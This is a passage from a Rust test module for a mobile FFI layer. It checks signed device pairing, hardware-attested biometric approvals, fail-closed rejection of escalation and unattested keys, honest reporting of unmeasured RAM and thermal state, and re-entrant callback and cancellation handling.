        assert_eq!(ok_pair["cloud_bytes_sent"], 0);

        let dev_pk_hex = ok_pair["device_public_key_hex"].as_str().unwrap();
        let dev_pk = ed25519_mesh::hex_decode_exact::<32>(dev_pk_hex).unwrap();
        let pair_sig_hex = ok_pair["request_body"]["device_signature_hex"]
            .as_str()
            .unwrap();
        let pair_sig = ed25519_mesh::hex_decode_exact::<64>(pair_sig_hex).unwrap();
        let expected_pair_tx =
            build_pair_transcript("seeker-01", dev_pk_hex, "819424", 1_234_567_890_000);
        assert!(ed25519_verify(
            &dev_pk,
            expected_pair_tx.as_bytes(),
            &pair_sig
        ));

        // Remote EnableYolo escalation must be rejected fail-closed.
        let payload_sha = "aa".repeat(32);
        let yolo_cstr = CString::new(
            json!({
                "approval_id": "appr_0001",
                "payload_sha256": payload_sha,
                "decision": "enable_yolo",
                "biometric_modality": "face_id",
                "device_id": "seeker-01",
                "timestamp_ms": 1_234_567_890_000u64,
            })
            .to_string(),
        )
        .unwrap();
        let yolo_out = take_c_json(unsafe {
            ffi::sw_mobile_decide_remote_approval(lan_handle, yolo_cstr.as_ptr())
        });
        assert_eq!(yolo_out["ok"], false);

        // Bare `"biometric_modality": "face_id"` without hardware biometric enrollment must fail closed.
        let bare_once_cstr = CString::new(
            json!({
                "approval_id": "appr_0001",
                "payload_sha256": payload_sha,
                "decision": "once",
                "biometric_modality": "face_id",
                "device_id": "seeker-01",
                "timestamp_ms": 1_234_567_890_000u64,
            })
            .to_string(),
        )
        .unwrap();
        let bare_once_out = take_c_json(unsafe {
            ffi::sw_mobile_decide_remote_approval(lan_handle, bare_once_cstr.as_ptr())
        });
        assert_eq!(bare_once_out["ok"], false);
        assert_eq!(
            bare_once_out["error"],
            "biometric_hardware_attestation_required"
        );

        // P0 #1 (`AGENTS.md` Rule 2 documented security hardening):
        // Software `biometric_seed_hex`, caller-supplied `device_seed_hex`, and unattested raw
        // `biometric_pubkey_hex` MUST all fail closed on both pairing and approval decision!
        let challenge_nonce = "a1b2c3d4e5f60718293a4b5c6d7e8f90";
        for forbidden_pair in [
            json!({
                "pairing_uri": uri.format_uri(),
                "device_id": "seeker-01",
                "platform": "android",
                "biometric_seed_hex": "88".repeat(32),
            }),
            json!({
                "pairing_uri": uri.format_uri(),
                "device_id": "seeker-01",
                "platform": "android",
                "device_seed_hex": "77".repeat(32),
            }),
        ] {
            let cstr = CString::new(forbidden_pair.to_string()).unwrap();
            let out =
                take_c_json(unsafe { ffi::sw_mobile_pair_lan_node(lan_handle, cstr.as_ptr()) });
            assert_eq!(out["ok"], false, "{out}");
            assert_eq!(out["error"], "software_biometric_seed_forbidden");
        }

        let unattested_pair_cstr = CString::new(
            json!({
                "pairing_uri": uri.format_uri(),
                "device_id": "seeker-01",
                "platform": "android",
                "biometric_pubkey_hex": "11".repeat(32),
            })
            .to_string(),
        )
        .unwrap();
        let unattested_pair_out = take_c_json(unsafe {
            ffi::sw_mobile_pair_lan_node(lan_handle, unattested_pair_cstr.as_ptr())
        });
        assert_eq!(unattested_pair_out["ok"], false);
        assert_eq!(
            unattested_pair_out["error"],
            "biometric_hardware_attestation_required"
        );

        let seed_once_cstr = CString::new(
            json!({
                "approval_id": "appr_0001",
                "payload_sha256": payload_sha,
                "decision": "once",
                "biometric_modality": "face_id",
                "device_id": "seeker-01",
                "timestamp_ms": 1_234_567_890_000u64,
                "biometric_challenge_nonce": challenge_nonce,
                "biometric_seed_hex": "88".repeat(32),
            })
            .to_string(),
        )
        .unwrap();
        let seed_once_out = take_c_json(unsafe {
            ffi::sw_mobile_decide_remote_approval(lan_handle, seed_once_cstr.as_ptr())
        });
        assert_eq!(seed_once_out["ok"], false);
        assert_eq!(seed_once_out["error"], "software_biometric_seed_forbidden");

        // Enroll a hardware-attested NIST P-256 (`secp256r1`) biometric key signed by a platform
        // hardware attestation root, verify desktop `POST /api/mesh/pair` ack signature via
        // `sw_mobile_record_network_outcome`, sign poll headers via `sw_mobile_sign_mesh_poll_headers`,
        // and approve `once` with a fresh P-256 `ECDSA-SHA256` signature over `biometric_challenge_nonce`!
        let hw_root_sk = [0x31u8; 32];
        let hw_root_pk = p256_public_key_uncompressed(&hw_root_sk).expect("root P-256 pk");
        let hw_root_pk_hex = ed25519_mesh::hex_encode(&hw_root_pk);

        let hw_bio_sk = [0x42u8; 32];
        let hw_bio_pk = p256_public_key_uncompressed(&hw_bio_sk).expect("bio P-256 pk");
        let hw_bio_pk_hex = ed25519_mesh::hex_encode(&hw_bio_pk);

        let attest_tx = build_hardware_biometric_attestation_transcript(
            "seeker-01",
            "android",
            &hw_bio_pk_hex,
            true,
        );
        let attest_sig_raw =
            p256_sign_sha256_rfc6979(&hw_root_sk, attest_tx.as_bytes()).expect("attest sign");
        let attest_sig_der = p256_encode_der_signature(&attest_sig_raw);
        let attest_sig_hex = ed25519_mesh::hex_encode(&attest_sig_der);

        let attested_pair_cstr = CString::new(
            json!({
                "pairing_uri": uri.format_uri(),
                "device_id": "seeker-01",
                "device_name": "Solana Seeker",
                "platform": "android",
                "timestamp_ms": 1_234_567_890_000u64,
                "hardware_attestation": {
                    "algorithm": "p256_ecdsa_sha256",
                    "biometric_pubkey_hex": hw_bio_pk_hex,
                    "attestation_root_pubkey_hex": hw_root_pk_hex,
                    "attestation_cert_signature_hex": attest_sig_hex,
                    "key_provenance": "strongbox",
                    "hardware_backed": true,
                }
            })
            .to_string(),
        )
        .unwrap();
        let attested_pair_out = take_c_json(unsafe {
            ffi::sw_mobile_pair_lan_node(lan_handle, attested_pair_cstr.as_ptr())
        });
        assert_eq!(attested_pair_out["ok"], true, "{attested_pair_out}");
        assert_eq!(attested_pair_out["biometric_hardware_attested"], true);

        // Polling BEFORE `desktop_signature_hex` is verified must fail closed!
        let poll_req_cstr = CString::new(
            json!({
                "endpoint": "http://192.168.1.42:7777",
                "device_id": "seeker-01",
                "timestamp_ms": 1_234_567_891_000u64,
            })
            .to_string(),
        )
        .unwrap();
        let premature_poll = take_c_json(unsafe {
            ffi::sw_mobile_sign_mesh_poll_headers(lan_handle, poll_req_cstr.as_ptr())
        });
        assert_eq!(premature_poll["ok"], false);
        assert_eq!(premature_poll["error"], "desktop_paired_ack_unverified");

        // Verify desktop `POST /api/mesh/pair` ack signature via `sw_mobile_record_network_outcome`.
        let desktop_sk = [0x22u8; 32];
        let ack_tx = build_paired_ack_transcript("seeker-01", dev_pk_hex, 1_234_567_890_000);
        let desktop_ack_sig =
            ed25519_mesh::hex_encode(&ed25519_sign(&desktop_sk, ack_tx.as_bytes()));
        let outcome_cstr = CString::new(
            json!({
                "purpose": "mesh_pair_ack_verified",
                "url": "http://192.168.1.42:7777/api/mesh/pair",
                "resolved_ip": "192.168.1.42",
                "status_code": 200,
                "tx_bytes": 512,
                "rx_bytes": 256,
                "device_id": "seeker-01",
                "device_public_key_hex": dev_pk_hex,
                "timestamp_ms": 1_234_567_890_000u64,
                "desktop_public_key_hex": ed25519_mesh::hex_encode(&desktop_pk),
                "desktop_signature_hex": desktop_ack_sig,
            })
            .to_string(),
        )
        .unwrap();
        let outcome_out = take_c_json(unsafe {
            ffi::sw_mobile_record_network_outcome(lan_handle, outcome_cstr.as_ptr())
        });
        assert_eq!(outcome_out["ok"], true, "{outcome_out}");
        assert_eq!(outcome_out["paired_ack_verified"], true);

        // Now `sw_mobile_sign_mesh_poll_headers` succeeds and produces verifiable Ed25519 headers!
        let poll_out = take_c_json(unsafe {
            ffi::sw_mobile_sign_mesh_poll_headers(lan_handle, poll_req_cstr.as_ptr())
        });
        assert_eq!(poll_out["ok"], true, "{poll_out}");
        let poll_sig = ed25519_mesh::hex_decode_exact::<64>(
            poll_out["headers"]["x-selfware-mesh-sig"].as_str().unwrap(),
        )
        .unwrap();
        let expected_poll_tx = build_poll_approvals_transcript("seeker-01", 1_234_567_891_000);
        assert!(ed25519_verify(
            &dev_pk,
            expected_poll_tx.as_bytes(),
            &poll_sig
        ));

        // Fresh NIST P-256 `ECDSA-SHA256` hardware biometric assertion over `biometric_challenge_nonce` succeeds!
        let expected_bio_tx = build_biometric_assertion_transcript(
            "seeker-01",
            "appr_0001",
            challenge_nonce,
            &payload_sha,
            "once",
            1_234_567_890_000,
            "fingerprint_strongbox",
        );
        let p256_bio_sig_raw =
            p256_sign_sha256_rfc6979(&hw_bio_sk, expected_bio_tx.as_bytes()).expect("bio sign");
        let p256_bio_sig_der_hex =
            ed25519_mesh::hex_encode(&p256_encode_der_signature(&p256_bio_sig_raw));

        let once_cstr = CString::new(
            json!({
                "approval_id": "appr_0001",
                "payload_sha256": payload_sha,
                "decision": "once",
                "biometric_modality": "fingerprint_strongbox",
                "device_id": "seeker-01",
                "timestamp_ms": 1_234_567_890_000u64,
                "biometric_challenge_nonce": challenge_nonce,
                "biometric_assertion_sig_hex": p256_bio_sig_der_hex,
            })
            .to_string(),
        )
        .unwrap();
        let once_out = take_c_json(unsafe {
            ffi::sw_mobile_decide_remote_approval(lan_handle, once_cstr.as_ptr())
        });
        assert_eq!(once_out["ok"], true, "{once_out}");
        assert_eq!(once_out["decision"], "once");
        assert_eq!(once_out["biometric_key_signature_valid"], true);
        assert_eq!(once_out["hardware_attestation_verified"], true);
        assert_eq!(once_out["biometric_verified"], true);
        let dec_sig_hex = once_out["request_body"]["signature_hex"].as_str().unwrap();
        let dec_sig = ed25519_mesh::hex_decode_exact::<64>(dec_sig_hex).unwrap();
        let expected_dec_tx = build_approval_decision_transcript(
            "appr_0001",
            &payload_sha,
            "once",
            1_234_567_890_000,
            "fingerprint_strongbox",
        );
        assert!(ed25519_verify(
            &dev_pk,
            expected_dec_tx.as_bytes(),
            &dec_sig
        ));
        let req_bio_sig_bytes = ed25519_mesh::hex_decode(
            once_out["request_body"]["biometric_assertion_sig_hex"]
                .as_str()
                .unwrap(),
        )
        .unwrap();
        assert!(p256_verify_sha256(
            &hw_bio_pk,
            expected_bio_tx.as_bytes(),
            &req_bio_sig_bytes
        ));

        unsafe { ffi::sw_mobile_destroy(lan_handle) };
    }

    #[test]
    fn memory_warning_refresh_and_diagnose_environment_thermal_honesty() {
        // 1. MemoryWarning profile refresh stores live measured available RAM without clamping
        //    to 1_536, and clears `ram_measured = false` + `available_ram_mb = 0` when unmeasured.
        let mut profile = MobileDeviceProfile {
            platform: MobilePlatform::Ios,
            total_ram_mb: 8_192,
            available_ram_mb: 5_000,
            ram_measured: true,
            performance_cores: 6,
            efficiency_cores: 0,
            has_metal: true,
            has_vulkan: false,
            thermal_state: ThermalState::Nominal,
            thermal_measured: false,
            low_power_mode: false,
            low_power_measured: false,
            privacy_mode: PrivacyMode::SovereignDeviceOnly,
        };
        let fresh_measured = MobileDeviceProfile {
            available_ram_mb: 3_200,
            ram_measured: true,
            ..profile.clone()
        };
        ffi::apply_memory_warning_profile_refresh(&mut profile, &fresh_measured);
        assert!(profile.ram_measured);
        assert_eq!(profile.available_ram_mb, 3_200);

        let fresh_unmeasured = MobileDeviceProfile {
            available_ram_mb: 9_999,
            ram_measured: false,
            ..profile.clone()
        };
        ffi::apply_memory_warning_profile_refresh(&mut profile, &fresh_unmeasured);
        assert!(!profile.ram_measured);
        assert_eq!(profile.available_ram_mb, 0);
        let fallback_plan = plan_mobile_runtime(&profile);
        assert_eq!(fallback_plan.recommended_tier, ModelTier::Tier1RouterOnly);
        assert!(fallback_plan.notes.contains("available_ram_unmeasured"));

        // 2. DiagnoseEnvironment thermal fields emit `"thermal_measured": false` and
        //    `"thermal_state": "unmeasured"` whenever thermal state is not measured,
        //    and emit the measured snake_case state only when `thermal_measured == true`.
        assert_eq!(
            ffi::diagnose_environment_thermal_fields(false, ThermalState::Nominal),
            (false, json!("unmeasured"))
        );
        assert_eq!(
            ffi::diagnose_environment_thermal_fields(true, ThermalState::Serious),
            (true, json!("serious"))
        );

        let tmp = TestTempDir::new("diag_env_thermal");
        let dir_cstr = CString::new(tmp.path().to_str().unwrap()).unwrap();
        let key = [0x42u8; 32];
        let handle = unsafe { ffi::sw_mobile_init(dir_cstr.as_ptr(), key.as_ptr(), 32, 0) };
        assert!(!handle.is_null());

        let diag_cmd = CString::new("Diagnose environment proxy config").unwrap();
        let diag_out = take_c_json(unsafe {
            ffi::sw_mobile_voice_command(
                handle,
                diag_cmd.as_ptr(),
                ptr::null(),
                None,
                ptr::null_mut(),
            )
        });
        assert_eq!(diag_out["ok"], true, "{diag_out}");
        assert_eq!(diag_out["tool"], "diagnose_environment");
        let host = probe_host_device_profile(PrivacyMode::SovereignDeviceOnly);
        assert_eq!(diag_out["thermal_measured"], host.thermal_measured);
        if !host.thermal_measured {
            assert_eq!(diag_out["thermal_state"], "unmeasured");
        }

        // 3. Foreground profile refresh MUST also clear cached `ram_measured = true` /
        //    `available_ram_mb` (and `thermal_measured = true`) whenever the fresh OS probe
        //    is unmeasured (`Issue 8`).
        let mut fg_profile = MobileDeviceProfile {
            available_ram_mb: 6_400,
            ram_measured: true,
            thermal_state: ThermalState::Serious,
            thermal_measured: true,
            ..profile.clone()
        };
        let unmeasured_fg = MobileDeviceProfile {
            available_ram_mb: 7_777,
            ram_measured: false,
            thermal_state: ThermalState::Nominal,
            thermal_measured: false,
            ..profile
        };
        ffi::apply_foreground_profile_refresh(&mut fg_profile, &unmeasured_fg);
        assert!(!fg_profile.ram_measured);
        assert_eq!(fg_profile.available_ram_mb, 0);
        assert!(!fg_profile.thermal_measured);
        let fg_plan = plan_mobile_runtime(&fg_profile);
        assert_eq!(fg_plan.recommended_tier, ModelTier::Tier1RouterOnly);
        assert!(fg_plan.notes.contains("available_ram_unmeasured"));

        // Also exercise live `sw_mobile_on_lifecycle_event(handle, 0)` (Foreground) after
        // seeding stale measured telemetry on the handle.
        unsafe {
            ffi::sw_mobile_seed_device_profile_for_test(
                handle,
                123_456,
                true,
                ThermalState::Serious,
                true,
            );
        }
        assert_eq!(unsafe { ffi::sw_mobile_on_lifecycle_event(handle, 0) }, 0);
        let after_fg = take_c_json(unsafe { ffi::sw_mobile_probe_device_json(handle) });
        assert_eq!(after_fg["profile"]["ram_measured"], host.ram_measured);
        if !host.ram_measured {
            assert_eq!(after_fg["profile"]["available_ram_mb"], 0);
        }
        assert_eq!(
            after_fg["profile"]["thermal_measured"],
            host.thermal_measured
        );

        unsafe { ffi::sw_mobile_destroy(handle) };
    }

    #[test]
    fn ffi_v2_unlocked_callback_reentry_destroy_cancellation_and_action_fencing() {
        let tmp = TestTempDir::new("ffi_v2_reentry_fence");
        let vault_cstr = CString::new(tmp.path().to_str().unwrap()).unwrap();
        let key = [0x67u8; 32];
        let handle = unsafe { ffi::sw_mobile_init(vault_cstr.as_ptr(), key.as_ptr(), 32, 0) };
        assert!(!handle.is_null());

        // 1. Re-entrant FFI queries (`sw_mobile_privacy_ledger_json`, `sw_mobile_probe_device_json`,
        //    `sw_mobile_on_lifecycle_event`) inside `on_token_v2` MUST NOT deadlock (`P0 #1`: unlocked callbacks!).
        struct ReentryCtx {
            handle: *mut SwMobileHandle,
            calls: usize,
            cancel_on_second: bool,
            destroy_on_first: bool,
        }
        unsafe extern "C" fn reentry_cb(token: *const c_char, user_data: *mut c_void) -> i32 {
            assert!(!token.is_null());
            let ctx = unsafe { &mut *(user_data as *mut ReentryCtx) };
            ctx.calls += 1;
            if ctx.destroy_on_first {
                // Same-thread callback destroy MUST NOT deadlock or UAF!
                unsafe { ffi::sw_mobile_destroy(ctx.handle) };
                return 0;
            }
            let ledger = take_c_json(unsafe { ffi::sw_mobile_privacy_ledger_json(ctx.handle) });
            assert_eq!(ledger["ok"], true);
            let probe = take_c_json(unsafe { ffi::sw_mobile_probe_device_json(ctx.handle) });
            assert_eq!(probe["ok"], true);
            assert_eq!(
                unsafe { ffi::sw_mobile_on_lifecycle_event(ctx.handle, 0) },
                0
            );
            if ctx.cancel_on_second && ctx.calls >= 2 {
                0
            } else {
                1
            }
        }

        // First test clean `on_token_v2` cancellation (`0`): must abort before vault commit!
        let mut cancel_ctx = ReentryCtx {
            handle,
            calls: 0,
            cancel_on_second: true,
            destroy_on_first: false,
        };
        let prompt_cstr = CString::new("Build a daily water tracker with slider").unwrap();
        let cancelled_build = take_c_json(unsafe {
            ffi::sw_mobile_build_or_edit_micro_app_v2(
                handle,
                prompt_cstr.as_ptr(),
                ptr::null(),
                ptr::null(),
                Some(reentry_cb),
                (&mut cancel_ctx as *mut ReentryCtx).cast::<c_void>(),
            )
        });
        assert_eq!(cancelled_build["ok"], false, "{cancelled_build}");
        assert_eq!(cancelled_build["cancelled"], true);
        let listed_after_cancel =
            take_c_json(unsafe { ffi::sw_mobile_list_micro_apps_json(handle) });
        assert_eq!(
            listed_after_cancel["apps"].as_array().unwrap().len(),
            0,
            "cancelled synthesis must NEVER commit partial state into EncryptedVault"
        );

        // Next complete v1 synthesis cleanly with re-entrant queries on every chunk.
        let mut ok_ctx = ReentryCtx {
            handle,
            calls: 0,
            cancel_on_second: false,
            destroy_on_first: false,
        };
        let built_v1 = take_c_json(unsafe {
            ffi::sw_mobile_build_or_edit_micro_app_v2(
                handle,
                prompt_cstr.as_ptr(),
                ptr::null(),
                ptr::null(),
                Some(reentry_cb),
                (&mut ok_ctx as *mut ReentryCtx).cast::<c_void>(),
            )
        });
        assert_eq!(built_v1["ok"], true, "{built_v1}");
        assert!(ok_ctx.calls >= 2);
        let app_id = built_v1["bundle"]["id"].as_str().unwrap().to_string();
        let action_id = built_v1["bundle"]["swl_workflow"]["actions"][0]["id"]
            .as_str()
            .unwrap()
            .to_string();
        assert_eq!(built_v1["bundle"]["version"], 1);
        assert_eq!(built_v1["op_generation"], 1);

        // 2. Build a canonical fenced widget action via `sw_mobile_build_widget_action_json` (`op_generation=1, expected_version=1`).
        let widget_req_cstr = CString::new(
            json!({
                "app_id": app_id,
                "expected_version": 1,
                "op_generation": 1,
                "action_id": action_id,
                "inputs": { "note": "first glass", "ml": 250 }
            })
            .to_string(),
        )
        .unwrap();
        let built_action = take_c_json(unsafe {
            ffi::sw_mobile_build_widget_action_json(widget_req_cstr.as_ptr())
        });
        assert_eq!(built_action["ok"], true, "{built_action}");
        let payload_json = built_action["action_payload_json"].as_str().unwrap();

        let app_id_cstr = CString::new(app_id.clone()).unwrap();
        let payload_cstr = CString::new(payload_json).unwrap();
        let disp_ok = take_c_json(unsafe {
            ffi::sw_mobile_dispatch_action(handle, app_id_cstr.as_ptr(), payload_cstr.as_ptr())
        });
        assert_eq!(disp_ok["ok"], true, "{disp_ok}");

        // Upgrade app to v2 -> advances `bundle.version = 2` and `op_generation = 2`!
        let edit_cstr = CString::new("Add a 10 minute hydration reminder timer").unwrap();
        let built_v2 = take_c_json(unsafe {
            ffi::sw_mobile_build_or_edit_micro_app_v2(
                handle,
                edit_cstr.as_ptr(),
                app_id_cstr.as_ptr(),
                ptr::null(),
                None,
                ptr::null_mut(),
            )
        });
        assert_eq!(built_v2["ok"], true, "{built_v2}");
        assert_eq!(built_v2["bundle"]["version"], 2);
        assert_eq!(built_v2["op_generation"], 2);

        // Stale v1 action payload (`expected_version=1, op_generation=1`) MUST now be rejected by the completion fence!
        let stale_disp = take_c_json(unsafe {
            ffi::sw_mobile_dispatch_action(handle, app_id_cstr.as_ptr(), payload_cstr.as_ptr())
        });
        assert_eq!(stale_disp["ok"], false, "{stale_disp}");
        assert!(
            stale_disp["error"]
                .as_str()
                .unwrap_or("")
                .contains("fence mismatch"),
            "expected stale fence rejection, got {stale_disp}"
        );

        // 3. Same-thread re-entrant `sw_mobile_destroy(handle)` inside `on_token_v2` must abort cleanly without deadlock!
        let mut destroy_ctx = ReentryCtx {
            handle,
            calls: 0,
            cancel_on_second: false,
            destroy_on_first: true,
        };
        let destroyed_mid_stream = take_c_json(unsafe {
            ffi::sw_mobile_voice_command_v2(
                handle,
                prompt_cstr.as_ptr(),
                ptr::null(),
                Some(reentry_cb),
                (&mut destroy_ctx as *mut ReentryCtx).cast::<c_void>(),
            )
        });
        assert_eq!(destroyed_mid_stream["ok"], false, "{destroyed_mid_stream}");

        // Post-destroy calls on the retired shell pointer fail safely without UB (`ok: false` / `-1`).
        assert_eq!(unsafe { ffi::sw_mobile_cancel_operation(handle, 0) }, -1);
        let post_destroy_probe = take_c_json(unsafe { ffi::sw_mobile_probe_device_json(handle) });
        assert_eq!(post_destroy_probe["ok"], false);
    }
}
